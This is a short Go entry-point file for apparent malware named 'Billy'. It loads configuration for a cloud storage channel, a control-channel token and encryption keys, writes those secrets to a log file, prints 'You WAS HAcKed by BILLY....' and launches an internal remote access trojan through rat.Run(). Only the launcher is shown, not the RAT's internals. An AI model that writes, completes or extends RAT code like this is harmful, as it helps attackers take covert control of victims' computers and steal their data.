package main

import (
	"Billy/agent/internal/config"
	"Billy/agent/internal/logger"
	"Billy/agent/internal/rat"
	"Billy/pkg/constants"
	"fmt"
	"log/slog"
	"os"
	"path/filepath"
)

func main() {
	logPath := filepath.Join(constants.HomeDir, "billylog.txt")

	logFile, err := os.OpenFile(logPath, os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0644)
	if err != nil {
		fmt.Printf("Failed to open log file: %v\n", err)
		os.Exit(1)
	}
	defer logFile.Close()

	logger.Init(logger.Config{
		Level:     slog.LevelDebug,
		AddSource: true,
		JSON:      false,
		Output:    logFile,
	})

	config, err := config.Load()

	if err != nil {
		logger.Error("Failed to load config", "error", err)
		os.Exit(1)
	}

	logger.Debug(fmt.Sprintf("Storage factory = %v\n", config.CloudStorageFactory))
	logger.Debug(fmt.Sprintf("Storage token = %s\n", config.CloudStorageToken))
	logger.Debug(fmt.Sprintf("Control channel token = %s\n", config.ControlChannelToken))
	logger.Debug(fmt.Sprintf("Encryption keys = %v\n", config.EncryptionKeys))
	logger.Debug(fmt.Sprintf("Branch path = %s\n", config.BranchPath))

	fmt.Println("You WAS HAcKed by BILLY....")

	if err := rat.Run(); err != nil {
		logger.Error("Failed to run RAT: " + err.Error())
	}

}
